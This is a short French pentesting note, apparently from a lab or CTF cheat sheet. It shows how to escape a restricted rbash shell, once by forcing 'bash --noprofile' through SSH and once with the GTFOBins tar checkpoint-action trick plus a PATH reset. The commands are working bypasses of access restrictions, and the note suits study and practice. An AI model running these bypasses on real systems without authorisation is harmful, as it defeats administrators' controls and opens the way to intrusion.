---
icon: terminal
---

# Sortir de RBash vers Bash normal - Linux

### SSH rbash :

L'utilisateur `mindy` utilise actuellement un shell `rbash` qui limite l'exécution de nombreuses commandes.

<figure><img src="../.gitbook/assets/image (2592).png" alt=""><figcaption></figcaption></figure>

Pour contourner cette restriction, nous utilisons la commande suivante lors de la connexion SSH pour obtenir un shell Bash :

```bash
ssh mindy@10.10.10.51 -t "bash --noprofile"
```

<figure><img src="../.gitbook/assets/image (2593).png" alt=""><figcaption></figcaption></figure>

### **Contournement de rbash - tar**

Nous nous connectons en tant qu’Ayush, mais nous sommes limités à une shell `rbash`.

<figure><img src="../.gitbook/assets/{E7269D07-4C20-424B-9EF7-9E712E9408C2}.png" alt=""><figcaption></figcaption></figure>

Liste des commandes disponibles :

```bash
compgen -c
```

Nous trouvons `tar` et contournons `rbash` avec :

<figure><img src="../.gitbook/assets/image (2878).png" alt="" width="279"><figcaption></figcaption></figure>

{% embed url="https://gtfobins.github.io/gtfobins/tar/#shell" %}

```bash
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec/bin/bash
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

<figure><img src="../.gitbook/assets/{BD5A2740-866A-49E0-82EF-6940008D6F95}.png" alt=""><figcaption></figcaption></figure>
